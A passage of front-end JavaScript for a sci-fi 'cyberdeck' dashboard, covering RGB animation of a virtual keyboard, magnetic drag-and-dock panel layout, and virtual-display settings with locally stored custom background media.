          } else if (mode === 'rainbow-wave') {
            const hue = (km.col * 24 + km.row * 14 - t * 135) % 360;
            rgb = hslToRgbArray(hue, 94, 58);
            intensity = 0.44 + 0.14 * Math.sin(t * 2.8 + km.col * 0.45);
          } else if (mode === 'breathing') {
            const wave = 0.5 + 0.5 * Math.sin(t * 2.2);
            rgb = mixRgb(c1, c2, 0.5 + 0.5 * Math.sin(t * 1.1 + km.col * 0.15));
            intensity = 0.14 + wave * 0.58;
          } else if (mode === 'matrix-rain') {
            const dropY = ((t * 4.4 + km.col * 1.37) % 8.5) - 1.5;
            const dist = dropY - km.row;
            if (dist >= 0 && dist < 2.8) {
              const tail = 1 - dist / 2.8;
              rgb = dist < 0.65 ? [225, 255, 240] : mixRgb(c2, c1, tail * 0.4);
              intensity = 0.25 + tail * 0.68;
            } else {
              rgb = c2;
              intensity = 0.1;
            }
          } else if (mode === 'cyber-plasma') {
            const p = Math.sin(km.col * 0.45 + t * 2.4) + Math.cos(km.row * 0.72 - t * 1.9) + Math.sin((km.col + km.row) * 0.35 + t * 1.4);
            const norm = 0.5 + p / 6;
            rgb = mixRgb(c1, c2, norm);
            intensity = 0.22 + norm * 0.52;
          } else if (mode === 'starlight') {
            const spark = Math.pow(0.5 + 0.5 * Math.sin(t * 2.6 + km.phase), 5);
            rgb = mixRgb(c1, c2, spark);
            intensity = 0.12 + spark * 0.72;
          } else if (mode === 'reactive-ripple') {
            rgb = mixRgb(c1, c2, km.col / 14);
            intensity = 0.16;
          } else {
            // static-rgb
            rgb = mixRgb(c1, c2, km.col / 14);
            intensity = 0.42;
          }

          // Superimpose real-time radial keypress shockwave ripples!
          if (activeKbdRipples.length && mode !== 'off') {
            for (let r = 0; r < activeKbdRipples.length; r += 1) {
              const rip = activeKbdRipples[r];
              const ageSec = (now - rip.born) / 1000;
              const radius = ageSec * 16.5;
              const dist = Math.hypot((km.row - rip.row) * 1.35, km.col - rip.col);
              const band = Math.max(0, 1 - Math.abs(dist - radius) / 2.35);
              if (band > 0.05) {
                const fade = Math.max(0, 1 - ageSec / 0.78);
                const boost = band * fade;
                rgb = mixRgb(rgb, [255, 255, 255], boost * 0.72);
                intensity = Math.min(0.95, intensity + boost * 0.78);
              }
            }
          }

          const alpha = Math.max(0.06, Math.min(0.85, intensity * bright));
          const borderA = Math.max(0.24, Math.min(1, (0.35 + intensity * 0.65) * bright));
          const glowPx = Math.round(4 + alpha * 18);
          km.btn.style.setProperty('--key-rgb', `${rgb[0]}, ${rgb[1]}, ${rgb[2]}`);
          km.btn.style.setProperty('--key-alpha', alpha.toFixed(2));
          km.btn.style.setProperty('--key-border-a', borderA.toFixed(2));
          km.btn.style.setProperty('--key-glow-px', `${glowPx}px`);
        }
      };
      kbdRgbRafId = global.requestAnimationFrame(drawRgbFrame);
    }

    function renderFloatingKeyboardRows() {
      kbdRowsWrap.textContent = '';
      kbdKeyEls.clear();
      kbdKeyMatrix.length = 0;
      const rows = [
        {
          fn: true,
          keys: [
            ['ESC', 'ESC'], ['TAB', 'TAB'], ['UP', '↑'], ['DOWN', '↓'], ['LEFT', '←'], ['RIGHT', '→'],
            ['HOME', 'HOME'], ['END', 'END'], ['CTRL+C', 'CTRL+C'], ['PWSH', 'PWSH'], ['UPDATE', 'UPDATE'], ['FILES', 'FILES'], ['CLEAR', 'CLEAR']
          ]
        },
        { keys: [['`'], ['1'], ['2'], ['3'], ['4'], ['5'], ['6'], ['7'], ['8'], ['9'], ['0'], ['-'], ['='], ['BKSP', '⌫ BKSP', 'wide']] },
        { keys: [['TAB', 'TAB', 'wide'], ['q'], ['w'], ['e'], ['r'], ['t'], ['y'], ['u'], ['i'], ['o'], ['p'], ['['], [']'], ['\\']] },
        { keys: [['CAPS', 'CAPS', 'wide'], ['a'], ['s'], ['d'], ['f'], ['g'], ['h'], ['j'], ['k'], ['l'], [';'], ['\''], ['ENTER', '↵ ENTER', 'xwide']] },
        { keys: [['SHIFT', '⇧ SHIFT', 'wide'], ['z'], ['x'], ['c'], ['v'], ['b'], ['n'], ['m'], [','], ['.'], ['/'], ['|'], ['SHIFT', 'SHIFT ⇧', 'wide']] },
        { keys: [['~', '~'], ['-', '-'], ['SPACE', 'SPACE', 'space'], [':', ':'], ['\\', '\\'], ['/', '/']] }
      ];

      const frag = document.createDocumentFragment();
      rows.forEach((r, rowIdx) => {
        const rowEl = SEC.el('div', { className: 'cmd-kbd-row' });
        r.keys.forEach((item, colIdx) => {
          const code = item[0];
          let lbl = item[1] || code;
          if (!item[1]) {
            if (/^[a-z]$/.test(code)) lbl = (kbdShift !== kbdCaps) ? code.toUpperCase() : code;
            else if (kbdShift && KBD_SHIFT_MAP[code]) lbl = KBD_SHIFT_MAP[code];
          }
          const sizeCls = item[2] ? ` cmd-kbd-key--${item[2]}` : '';
          const fnCls = r.fn ? ' cmd-kbd-key--fn' : '';
          const okCls = code === 'ENTER' ? ' cmd-kbd-key--ok' : '';
          const actCls = (code === 'SHIFT' && kbdShift) || (code === 'CAPS' && kbdCaps) ? ' cmd-kbd-key--active' : '';
          const btn = SEC.el('button', {
            type: 'button',
            className: `cmd-kbd-key${fnCls}${sizeCls}${okCls}${actCls}`,
            text: lbl,
            onMouseDown: (ev) => { ev.preventDefault(); },
            onClick: () => {
              triggerKbdRipple(rowIdx, colIdx, btn);
              pressVirtualKey(code);
            }
          });
          const keyEntry = { btn, code: code.toLowerCase(), row: rowIdx, col: colIdx, phase: (rowIdx * 5.7 + colIdx * 3.1) % (Math.PI * 2) };
          kbdKeyMatrix.push(keyEntry);
          kbdKeyEls.set(code.toLowerCase(), keyEntry);
          rowEl.appendChild(btn);
        });
        frag.appendChild(rowEl);
      });
      kbdRowsWrap.appendChild(frag);
      if (kbdVisible) startKbdRgbLoop();
    }

    const kbdDockBtn = SEC.el('button', {
      type: 'button',
      id: 'cmd-kbd-dock-btn',
      className: 'cmd-mini-btn cmd-mini-btn--ok',
      text: deckLayout.kbdDocked ? '⬈ UNDOCK' : '⬋ DOCK',
      title: 'Auto-Fit Dock Keyboard at Bottom or Detach into Free-Floating Magnetic Keyboard',
      onClick: () => toggleKeyboardDock()
    });

    const kbdHeadEl = SEC.el('div', { className: 'cmd-kbd-head cmd-panel-drag-handle' }, [
      SEC.el('div', { className: 'hud-window__titlegroup' }, [
        SEC.el('span', { className: 'hud-diode hud-diode--emerald' }),
        SEC.el('span', { text: '⌨ MECHANICAL RGB KEYBOARD (DRAG & MAGNETIC SNAP)' }),
        kbdTargetLbl
      ]),
      SEC.el('div', { className: 'cmd-action-row' }, [
        kbdDockBtn,
        SEC.el('button', {
          type: 'button',
          className: 'cmd-mini-btn',
          text: 'CENTER',
          onClick: () => {
            if (deckLayout.kbdDocked) toggleKeyboardDock();
            delete deckLayout.pos.kbd;
            saveDeckLayout();
            floatingKbdEl.style.left = '50%';
            floatingKbdEl.style.top = '';
            floatingKbdEl.style.bottom = '0.65rem';
            floatingKbdEl.style.width = '';
            floatingKbdEl.style.height = '';
            floatingKbdEl.style.transform = 'translateX(-50%)';
          }
        }),
        SEC.el('button', {
          type: 'button',
          className: 'cmd-mini-btn cmd-mini-btn--amber',
          text: 'HIDE ×',
          onClick: () => toggleFloatingKeyboard(false)
        })
      ])
    ]);

    const floatingKbdEl = SEC.el('aside', {
      id: 'hud-cmd-keyboard',
      className: 'cmd-floating-kbd is-hidden',
      'aria-label': 'Dockable, Resizable Mechanical Gaming RGB Cyberdeck Keyboard'
    }, [kbdHeadEl, kbdRowsWrap]);

    // Fixed-Alignment Auto-Dock Drop-Zone Target Preview + Magnetic Seam Alignment Guides
    const dropZoneLblEl = SEC.el('span', { className: 'cmd-dropzone-preview__lbl', text: '⬋ SNAP & AUTO-FIT DOCK' });
    const dropZoneEl = SEC.el('div', { className: 'cmd-dropzone-preview', 'aria-hidden': 'true' }, [dropZoneLblEl]);
    const snapGuideV = SEC.el('div', { className: 'cmd-snap-guide cmd-snap-guide--v', 'aria-hidden': 'true' });
    const snapGuideH = SEC.el('div', { className: 'cmd-snap-guide cmd-snap-guide--h', 'aria-hidden': 'true' });
    let activeDropSlot = null;
    const allManagedPanels = {
      rail: leftRailEl,
      center: companionWin,
      main: mainWin,
      bottom: bottomDockEl,
      kbd: floatingKbdEl
    };

    function clearMagneticVisuals() {
      snapGuideV.classList.remove('is-visible');
      snapGuideH.classList.remove('is-visible');
      dropZoneEl.classList.remove('is-visible');
      Object.values(allManagedPanels).forEach((el) => {
        if (!el) return;
        el.classList.remove('is-drop-target', 'is-dragging-panel');
      });
      activeDropSlot = null;
    }

    function computeMagneticSnap(panelKey, candX, candY, w, h) {
      const SNAP_PX = 20;
      const SEAM = 6;
      const topBound = vDisplayFull && panelKey === 'kbd'
        ? 40
        : (topBarEl && topBarEl.offsetHeight ? topBarEl.getBoundingClientRect().bottom + SEAM : 54);
      const maxX = Math.max(SEAM, global.innerWidth - w - SEAM);
      const maxY = Math.max(topBound, global.innerHeight - h - SEAM);
      let bestX = Math.max(SEAM, Math.min(maxX, candX));
      let bestDx = SNAP_PX + 1;
      let guideX = null;
      let bestY = Math.max(topBound, Math.min(maxY, candY));
      let bestDy = SNAP_PX + 1;
      let guideY = null;

      const testX = (snapVal, guidePos) => {
        const clamped = Math.max(SEAM, Math.min(maxX, snapVal));
        const d = Math.abs(candX - clamped);
        if (d < bestDx) { bestDx = d; bestX = clamped; guideX = guidePos; }
      };
      const testY = (snapVal, guidePos) => {
        const clamped = Math.max(topBound, Math.min(maxY, snapVal));
        const d = Math.abs(candY - clamped);
        if (d < bestDy) { bestDy = d; bestY = clamped; guideY = guidePos; }
      };

      // 1. Magnetize to Viewport & Topbar / Taskbar Boundaries
      testX(SEAM, SEAM);
      testX(global.innerWidth - w - SEAM, global.innerWidth - SEAM);
      testX(Math.round((global.innerWidth - w) / 2), Math.round(global.innerWidth / 2));
      testY(topBound, topBound);
      testY(global.innerHeight - h - SEAM, global.innerHeight - SEAM);

      // 2. Magnetize to Every Other Visible Cyberdeck HUD Panel Drawer
      Object.entries(allManagedPanels).forEach(([otherKey, otherEl]) => {
        if (otherKey === panelKey || !otherEl || otherEl.classList.contains('is-hidden')) return;
        const r = otherEl.getBoundingClientRect();
        if (r.width < 40 || r.height < 40) return;
        testX(r.right + SEAM, r.right + SEAM * 0.5);
        testX(r.left - w - SEAM, r.left - SEAM * 0.5);
        testX(r.left, r.left);
        testX(r.right - w, r.right);
        testY(r.bottom + SEAM, r.bottom + SEAM * 0.5);
        testY(r.top - h - SEAM, r.top - SEAM * 0.5);
        testY(r.top, r.top);
        testY(r.bottom - h, r.bottom);
      });

      // 3. When Floating Keyboard is Used Over Virtual Screen Display, Magnetize to Virtual OS Windows & Monitor Edges Too!
      if (panelKey === 'kbd' && vDisplayVisible && vDesktopEl) {
        const dr = vDesktopEl.getBoundingClientRect();
        if (dr.width > 120 && dr.height > 120) {
          testX(dr.left + SEAM, dr.left + SEAM);
          testX(dr.right - w - SEAM, dr.right - SEAM);
          testX(Math.round(dr.left + (dr.width - w) / 2), Math.round(dr.left + dr.width / 2));
          testY(dr.bottom - h - SEAM, dr.bottom - SEAM);
          testY(dr.top + SEAM, dr.top + SEAM);
        }
        vOpenWindows.forEach((wObj) => {
          if (!wObj || wObj.minimized || !wObj.el || !wObj.el.isConnected) return;
          const wr = wObj.el.getBoundingClientRect();
          if (wr.width < 80 || wr.height < 60) return;
          testX(wr.left, wr.left);
          testX(wr.right - w, wr.right);
          testX(wr.right + SEAM, wr.right + SEAM * 0.5);
          testX(wr.left - w - SEAM, wr.left - SEAM * 0.5);
          testY(wr.bottom + SEAM, wr.bottom + SEAM * 0.5);
          testY(wr.top - h - SEAM, wr.top - SEAM * 0.5);
          testY(wr.bottom - h, wr.bottom);
        });
      }

      return { x: bestX, y: bestY, guideX, guideY };
    }

    function computeFixedDropZone(panelKey, clientX, clientY) {
      const topY = topBarEl && topBarEl.offsetHeight ? Math.round(topBarEl.getBoundingClientRect().bottom + 6) : 56;
      const vw = global.innerWidth;
      const vh = global.innerHeight;
      const dockH = (deckPrefs.showBottomDock && !deckLayout.undocked.bottom && bottomDockEl.offsetHeight) ? bottomDockEl.offsetHeight + 8 : 0;
      const mainH = Math.max(220, vh - topY - dockH - 10);
      const mainTop = (deckPrefs.showBottomDock && deckLayout.bottomDockPos === 'top' && !deckLayout.undocked.bottom)
        ? topY + dockH
        : topY;

      if (['rail', 'center', 'main'].includes(panelKey)) {
        const pct = clientX / Math.max(1, vw);
        const slotIdx = pct < 0.28 ? 0 : pct > 0.72 ? 2 : 1;
        const leftW = Math.min(280, Math.round(vw * 0.24));
        const rightW = Math.min(440, Math.round(vw * 0.30));
        const centerW = Math.max(260, vw - leftW - rightW - 24);
        const rect = slotIdx === 0
          ? { left: 6, top: mainTop, width: leftW, height: mainH }
          : slotIdx === 2
          ? { left: vw - rightW - 6, top: mainTop, width: rightW, height: mainH }
          : { left: leftW + 12, top: mainTop, width: centerW, height: mainH };
        const label = slotIdx === 0
          ? '⬋ SNAP & AUTO-FIT DOCK → LEFT SLOT'
          : slotIdx === 2
          ? '⬋ SNAP & AUTO-FIT DOCK → RIGHT SLOT'
          : '⬋ SNAP & AUTO-FIT DOCK → CENTER STAGE';
        return { kind: 'col', slotIdx, rect, label };
      }

      if (panelKey === 'bottom') {
        const pctX = clientX / Math.max(1, vw);
        if (pctX < 0.22) {
          return {
            kind: 'bottom',
            pos: 'left',
            rect: { left: 6, top: mainTop, width: 296, height: mainH },
            label: '⬋ SNAP & AUTO-FIT DOCK → LEFT COLUMN'
          };
        }
        if (pctX > 0.78) {
          return {
            kind: 'bottom',
            pos: 'right',
            rect: { left: vw - 302, top: mainTop, width: 296, height: mainH },
            label: '⬋ SNAP & AUTO-FIT DOCK → RIGHT COLUMN'
          };
        }
        const isTop = clientY < topY + Math.max(160, (vh - topY) * 0.38);
        const stripH = 122;
        return {
          kind: 'bottom',
          pos: isTop ? 'top' : 'bottom',
          rect: { left: 6, top: isTop ? topY : vh - stripH - 6, width: vw - 12, height: stripH },
          label: isTop ? '⬋ SNAP & AUTO-FIT DOCK → TOP TELEMETRY STRIP' : '⬋ SNAP & AUTO-FIT DOCK → BOTTOM TELEMETRY STRIP'
        };
      }

      if (panelKey === 'kbd' && companionVisible && !vDisplayFull && clientY > vh - 110) {
        return {
          kind: 'kbd-bottom',
          rect: { left: 6, top: vh - 226, width: vw - 12, height: 220 },
          label: '⬋ SNAP & AUTO-FIT DOCK KEYBOARD → BOTTOM DOCK'
        };
      }
      return null;
    }

    // Universal Magnetic Pointer Dragging + Fixed-Alignment Auto-Fit Snap-Docking on Drop!
    function wireModularPanelDrag(panelKey, panelEl, handleEl) {
      let dragState = null;
      const isFloatingNow = () => (panelKey === 'kbd' ? !deckLayout.kbdDocked : Boolean(companionVisible && deckLayout.undocked[panelKey]));

      panelEl.addEventListener('pointerdown', () => {
        if (isFloatingNow()) {
          panelEl.style.zIndex = (panelKey === 'kbd' && vDisplayFull) ? '9620' : String(++floatingPanelZ);
        }
      });
      // Save custom resized width/height whenever user finishes resizing floating keyboard
      panelEl.addEventListener('pointerup', () => {
        if (!isFloatingNow() || dragState) return;
        const r = panelEl.getBoundingClientRect();
        if (r.width >= 200 && r.height >= 120) {
          deckLayout.pos[panelKey] = {
            left: Math.max(6, Math.min(global.innerWidth - Math.round(r.width) - 6, Math.round(r.left))),
            top: Math.max(46, Math.min(global.innerHeight - Math.round(r.height) - 6, Math.round(r.top))),
            width: Math.round(r.width),
            height: Math.round(r.height)
          };
          saveDeckLayout();
        }
      });

      handleEl.addEventListener('pointerdown', (e) => {
        if (e.target.closest('button, input, select, a')) return;
        if (!companionVisible && panelKey !== 'kbd') return;
        const r = panelEl.getBoundingClientRect();
        dragState = {
          startX: e.clientX,
          startY: e.clientY,
          dx: e.clientX - r.left,
          dy: e.clientY - r.top,
          w: r.width,
          h: r.height,
          floating: isFloatingNow(),
          moved: false,
          initRect: r
        };
        if (dragState.floating) {
          panelEl.style.zIndex = (panelKey === 'kbd' && vDisplayFull) ? '9620' : String(++floatingPanelZ);
          panelEl.style.left = `${r.left}px`;
          panelEl.style.top = `${r.top}px`;
          panelEl.style.bottom = 'auto';
          panelEl.style.transform = 'none';
        }
        try { handleEl.setPointerCapture(e.pointerId); } catch (_e) { /* ignore */ }
      });
      handleEl.addEventListener('pointermove', (e) => {
        if (!dragState) return;
        if (!dragState.moved) {
          const dist = Math.hypot(e.clientX - dragState.startX, e.clientY - dragState.startY);
          if (dist < 14) return;
          dragState.moved = true;
          if (!dragState.floating) {
            dragState.floating = true;
            if (panelKey === 'kbd') {
              deckLayout.kbdDocked = false;
            } else {
              deckLayout.undocked[panelKey] = true;
            }
            const fw = Math.round(Math.min(global.innerWidth * 0.44, dragState.initRect.width));
            const fh = Math.round(Math.min(global.innerHeight * 0.62, dragState.initRect.height));
            dragState.w = fw;
            dragState.h = fh;
            dragState.dx = Math.min(dragState.dx, fw - 40);
            deckLayout.pos[panelKey] = {
              left: Math.round(dragState.initRect.left),
              top: Math.round(dragState.initRect.top),
              width: fw,
              height: fh
            };
            applyDeckLayoutToDom();
            panelEl.style.zIndex = (panelKey === 'kbd' && vDisplayFull) ? '9620' : String(++floatingPanelZ);
          }
          panelEl.classList.add('is-dragging-panel');
        }

        const wNow = dragState.w || panelEl.offsetWidth;
        const hNow = dragState.h || panelEl.offsetHeight;
        const rawX = e.clientX - dragState.dx;
        const rawY = e.clientY - dragState.dy;
        const snapped = computeMagneticSnap(panelKey, rawX, rawY, wNow, hNow);
        panelEl.style.left = `${Math.round(snapped.x)}px`;
        panelEl.style.top = `${Math.round(snapped.y)}px`;

        if (snapped.guideX !== null) {
          snapGuideV.style.left = `${Math.round(snapped.guideX)}px`;
          snapGuideV.classList.add('is-visible');
        } else {
          snapGuideV.classList.remove('is-visible');
        }
        if (snapped.guideY !== null) {
          snapGuideH.style.top = `${Math.round(snapped.guideY)}px`;
          snapGuideH.classList.add('is-visible');
        } else {
          snapGuideH.classList.remove('is-visible');
        }

        // Show Live Fixed-Alignment Auto-Fit Drop-Zone Preview so User Sees Exact Pixel-Locked Alignment Before Dropping!
        const zone = computeFixedDropZone(panelKey, e.clientX, e.clientY);
        activeDropSlot = zone;
        if (zone) {
          dropZoneEl.style.left = `${Math.round(zone.rect.left)}px`;
          dropZoneEl.style.top = `${Math.round(zone.rect.top)}px`;
          dropZoneEl.style.width = `${Math.round(zone.rect.width)}px`;
          dropZoneEl.style.height = `${Math.round(zone.rect.height)}px`;
          dropZoneLblEl.textContent = zone.label;
          dropZoneEl.classList.add('is-visible');
        } else {
          dropZoneEl.classList.remove('is-visible');
        }
      });
      const stopDrag = () => {
        if (!dragState) return;
        const didMove = dragState.moved;
        const slot = activeDropSlot;
        dragState = null;
        clearMagneticVisuals();
        if (!didMove) return;

        // ALWAYS Auto-Fit, Snap & Dock HUD Panel Drawers (rail, center, main, bottom) into Crisp Fixed Alignment After Dropping!
        if (['rail', 'center', 'main'].includes(panelKey)) {
          const targetIdx = slot && slot.kind === 'col' ? slot.slotIdx : deckLayout.colOrder.indexOf(panelKey);
          const filtered = deckLayout.colOrder.filter((k) => k !== panelKey);
          const clampedIdx = Math.max(0, Math.min(filtered.length, targetIdx));
          filtered.splice(clampedIdx, 0, panelKey);
          deckLayout.colOrder = filtered;
          deckLayout.undocked[panelKey] = false;
          delete deckLayout.pos[panelKey];
          saveDeckLayout();
          applyDeckLayoutToDom();
          playDeckSfx('tty-auth-ok');
          return;
        }

        if (panelKey === 'bottom') {
          deckLayout.bottomDockPos = (slot && slot.kind === 'bottom') ? slot.pos : deckLayout.bottomDockPos;
          deckLayout.undocked.bottom = false;
          delete deckLayout.pos.bottom;
          saveDeckLayout();
          applyDeckLayoutToDom();
          playDeckSfx('tty-auth-ok');
          return;
        }

        // Floating Keyboard: Snap-Dock Flush to Bottom if Dropped in Bottom Zone, Otherwise Clamp Strictly & Magnetize!
        if (panelKey === 'kbd' && slot && slot.kind === 'kbd-bottom') {
          deckLayout.kbdDocked = true;
          deckLayout.kbdDockPos = 'bottom';
          delete deckLayout.pos.kbd;
          saveDeckLayout();
          applyDeckLayoutToDom();
          playDeckSfx('tty-auth-ok');
          return;
        }

        const r = panelEl.getBoundingClientRect();
        const clampedL = Math.max(6, Math.min(global.innerWidth - Math.round(r.width) - 6, Math.round(r.left)));
        const clampedT = Math.max(40, Math.min(global.innerHeight - Math.round(r.height) - 6, Math.round(r.top)));
        panelEl.style.left = `${clampedL}px`;
        panelEl.style.top = `${clampedT}px`;
        deckLayout.pos[panelKey] = {
          left: clampedL,
          top: clampedT,
          width: Math.round(r.width),
          height: Math.round(r.height)
        };
        saveDeckLayout();
      };
      handleEl.addEventListener('pointerup', stopDrag);
      handleEl.addEventListener('pointercancel', stopDrag);
    }

    wireModularPanelDrag('rail', leftRailEl, railHeadEl);
    wireModularPanelDrag('center', companionWin, companionDragBar);
    wireModularPanelDrag('main', mainWin, mainTitleBar);
    wireModularPanelDrag('bottom', bottomDockEl, bottomDockBar);
    wireModularPanelDrag('kbd', floatingKbdEl, kbdHeadEl);

    global.addEventListener('resize', () => {
      if (companionVisible && overlay.classList.contains('is-open')) {
        applyDeckLayoutToDom();
        if (vDisplayVisible) applyVDisplayConfigToDom();
      }
    });

    // Reactive physical-keyboard key highlight + Mechanical RGB Shockwave Ripple!
    global.addEventListener('keydown', (e) => {
      if (!kbdVisible || !overlay.classList.contains('is-open')) return;
      const k = e.key === ' ' ? 'space' : e.key === 'Backspace' ? 'bksp' : e.key === 'Enter' ? 'enter' : e.key.toLowerCase();
      const entry = kbdKeyEls.get(k);
      if (entry) {
        triggerKbdRipple(entry.row, entry.col, entry.btn);
      }
    });

    function toggleFloatingKeyboard(force) {
      kbdVisible = typeof force === 'boolean' ? force : !kbdVisible;
      floatingKbdEl.classList.toggle('is-hidden', !kbdVisible);
      topKbdBtn.classList.toggle('is-active', kbdVisible);
      applyDeckLayoutToDom();
      if (kbdVisible) {
        renderFloatingKeyboardRows();
        syncKbdTargetLabel();
        startKbdRgbLoop();
        if (!deckLayout.kbdDocked) {
          floatingKbdEl.style.zIndex = vDisplayFull ? '9620' : String(++floatingPanelZ);
        }
        playDeckSfx('open');
      } else {
        stopKbdRgbLoop();
        playDeckSfx('close');
      }
    }

    // --- FS-OS VIRTUAL SCREEN DISPLAY (CyberDeckOS Debian KDE Prototype • Full Mode • Real 3D WORLD • Custom MP4/PNG/JPG BG • Conky HUD • Linux Boot • Resolution & Tray) ---
    let vDisplayVisible = false;
    let vDisplayFull = false;
    let vDisplayInitDone = false;
    let vOsBootPlayed = false;
    let vBootTimers = [];
    let vBootProgressTimer = 0;
    let vWinZ = 15;
    let vWinCascade = 0;
    let vStartMenuOpen = false;
    let vBgStudioOpen = false;
    let vVolPopOpen = false;
    let vNetPopOpen = false;
    const vOpenWindows = new Map();
    const V_WALLS = ['neon-apex', 'cyber-neon', 'hacker', 'synthwave', 'orbital', 'stealth'];
    let vWallIdx = 0;

    // Persistent Virtual Display Resolution, Theme, AndroidOS Transitions & Visual Adjustments (fs_vdisplay_cfg_v12)
    const VDISP_CFG_KEY = 'fs_vdisplay_cfg_v12';
    const VDISP_RESOLUTIONS = [
      { id: 'auto', label: 'AUTO (Native Fit)', w: 0, h: 0 },
      { id: '2560x1440', label: '2560 × 1440 (QHD 16:9)', w: 2560, h: 1440 },
      { id: '1920x1080', label: '1920 × 1080 (Full HD)', w: 1920, h: 1080 },
      { id: '1600x900', label: '1600 × 900 (HD+ 16:9)', w: 1600, h: 900 },
      { id: '1366x768', label: '1366 × 768 (Laptop)', w: 1366, h: 768 },
      { id: '1280x720', label: '1280 × 720 (HD 720p)', w: 1280, h: 720 }
    ];
    const VDISP_TRANSITIONS = [
      { id: 'hyper', label: 'Hyper-Snap (0.12s)' },
      { id: 'android', label: 'AndroidOS Smooth (0.24s)' },
      { id: 'cinematic', label: 'Cinematic Sci-Fi (0.38s)' },
      { id: 'instant', label: 'Instant (Zero Delay)' }
    ];
    function loadVDispCfg() {
      const def = { resolution: 'auto', scale: 100, brightness: 100, contrast: 100, nightLight: false, showConky: true, theme: 'neon-apex', transition: 'android' };
      try {
        const raw = global.localStorage && global.localStorage.getItem(VDISP_CFG_KEY);
        if (!raw) return def;
        const p = JSON.parse(raw);
        return {
          resolution: VDISP_RESOLUTIONS.some((r) => r.id === p.resolution) ? p.resolution : 'auto',
          scale: Math.max(85, Math.min(120, Number(p.scale) || 100)),
          brightness: Math.max(60, Math.min(120, Number(p.brightness) || 100)),
          contrast: Math.max(85, Math.min(120, Number(p.contrast) || 100)),
          nightLight: Boolean(p.nightLight),
          showConky: p.showConky !== false,
          theme: V_WALLS.includes(p.theme) ? p.theme : 'neon-apex',
          transition: VDISP_TRANSITIONS.some((t) => t.id === p.transition) ? p.transition : 'android'
        };
      } catch (_e) {
        return def;
      }
    }
    let vDispCfg = loadVDispCfg();
    function saveVDispCfg() {
      try {
        if (global.localStorage) global.localStorage.setItem(VDISP_CFG_KEY, JSON.stringify(vDispCfg));
      } catch (_e) { /* ignore */ }
    }

    // Persistent IndexedDB Custom Virtual Screen Background Media (Supports Looping .mp4/.webm Video & .png/.jpg/.jpeg/.webp/.gif Images!)
    const VBG_DB_NAME = 'fs_vdisplay_bg_v10';
    const VBG_STORE = 'media';
    let vBgObjectUrl = '';
    let vBgVideoEl = null;
    let vBgState = { kind: '', name: '', opacity: 95, fit: 'cover', paused: false };

    function openVBgDb() {
      return new Promise((resolve, reject) => {
        if (!global.indexedDB) { reject(new Error('IndexedDB unavailable')); return; }
        const req = global.indexedDB.open(VBG_DB_NAME, 1);
        req.onupgradeneeded = () => {
          const db = req.result;
          if (!db.objectStoreNames.contains(VBG_STORE)) db.createObjectStore(VBG_STORE);
        };
        req.onsuccess = () => resolve(req.result);
        req.onerror = () => reject(req.error || new Error('DB open failed'));
      });
    }

    async function saveVBgRecord(record) {
      try {
        const db = await openVBgDb();
        await new Promise((resolve, reject) => {
          const tx = db.transaction(VBG_STORE, 'readwrite');
          tx.objectStore(VBG_STORE).put(record, 'active');
          tx.oncomplete = () => resolve();
          tx.onerror = () => reject(tx.error);
        });
        db.close();
      } catch (_e) { /* fallback in-memory only */ }
    }

    async function clearVBgRecord() {
      try {
        const db = await openVBgDb();
        await new Promise((resolve, reject) => {
          const tx = db.transaction(VBG_STORE, 'readwrite');
          tx.objectStore(VBG_STORE).delete('active');
          tx.oncomplete = () => resolve();
          tx.onerror = () => reject(tx.error);
        });
        db.close();
      } catch (_e) { /* ignore */ }
    }

    async function loadVBgRecord() {
      try {
        const db = await openVBgDb();
        const rec = await new Promise((resolve, reject) => {
          const tx = db.transaction(VBG_STORE, 'readonly');
          const req = tx.objectStore(VBG_STORE).get('active');
          req.onsuccess = () => resolve(req.result || null);
          req.onerror = () => reject(req.error);
        });
        db.close();
        return rec;
      } catch (_e) {
        return null;
      }
    }

    const vBgLayerEl = SEC.el('div', { id: 'cmd-vscreen-bg-layer', className: 'cmd-vscreen-bg-layer is-empty', 'aria-hidden': 'true' });
    const vBgStatusLbl = SEC.el('div', { className: 'cmd-kv-v', text: 'Preset: Nebula Grid (Upload .mp4, .png, .jpg, .jpeg)' });
    const vBgPlayPauseBtn = SEC.el('button', {
      type: 'button',
      className: 'cmd-mini-btn',
      text: '⏸ PAUSE VIDEO',
      hidden: true,
      onClick: () => {
        if (!vBgVideoEl) return;
        if (vBgVideoEl.paused) {
          vBgVideoEl.play().catch(() => {});
          vBgState.paused = false;
          vBgPlayPauseBtn.textContent = '⏸ PAUSE VIDEO';
        } else {
          vBgVideoEl.pause();
          vBgState.paused = true;
          vBgPlayPauseBtn.textContent = '▶ PLAY VIDEO';
        }
      }
    });

    function applyVBgMediaDom(blob, meta) {
      if (vBgObjectUrl) {
        try { URL.revokeObjectURL(vBgObjectUrl); } catch (_e) { /* ignore */ }
        vBgObjectUrl = '';
      }
      vBgVideoEl = null;
      vBgLayerEl.textContent = '';

      if (!blob || !meta || !meta.kind) {
        vBgState = { kind: '', name: '', opacity: vBgState.opacity, fit: vBgState.fit, paused: false };
        vBgLayerEl.classList.add('is-empty');
        if (vDesktopEl) vDesktopEl.classList.remove('has-custom-bg');
        vBgPlayPauseBtn.setAttribute('hidden', '');
        vBgStatusLbl.textContent = `Preset: ${V_WALLS[vWallIdx].toUpperCase()} (Upload .mp4, .png, .jpg, .jpeg)`;
        return;
      }

      vBgState = {
        kind: meta.kind,
        name: meta.name || 'Custom Background',
        opacity: Math.max(25, Math.min(100, Number(meta.opacity) || vBgState.opacity || 95)),
        fit: meta.fit === 'contain' ? 'contain' : 'cover',
        paused: false
      };
      if (vBgOpRange) vBgOpRange.value = String(vBgState.opacity);
      if (vBgOpValLbl) vBgOpValLbl.textContent = `${vBgState.opacity}%`;
      vBgObjectUrl = URL.createObjectURL(blob);
      const fitCls = vBgState.fit === 'contain' ? ' is-contain' : '';

      let mediaNode;
      if (vBgState.kind === 'video') {
        mediaNode = document.createElement('video');
        mediaNode.className = `cmd-vscreen-bg-media${fitCls}`;
        mediaNode.muted = true;
        mediaNode.defaultMuted = true;
        mediaNode.loop = true;
        mediaNode.autoplay = true;
        mediaNode.playsInline = true;
        mediaNode.preload = 'auto';
        mediaNode.setAttribute('muted', '');
        mediaNode.setAttribute('loop', '');
        mediaNode.setAttribute('autoplay', '');
        mediaNode.setAttribute('playsinline', '');
        mediaNode.addEventListener('loadeddata', () => {
          mediaNode.muted = true;
          mediaNode.play().catch(() => {});
        });
        mediaNode.addEventListener('error', () => {
          vBgStatusLbl.textContent = `Video codec warning: ${vBgState.name} (try H.264 .mp4 or .webm)`;
        });
        mediaNode.src = vBgObjectUrl;
        mediaNode.load();
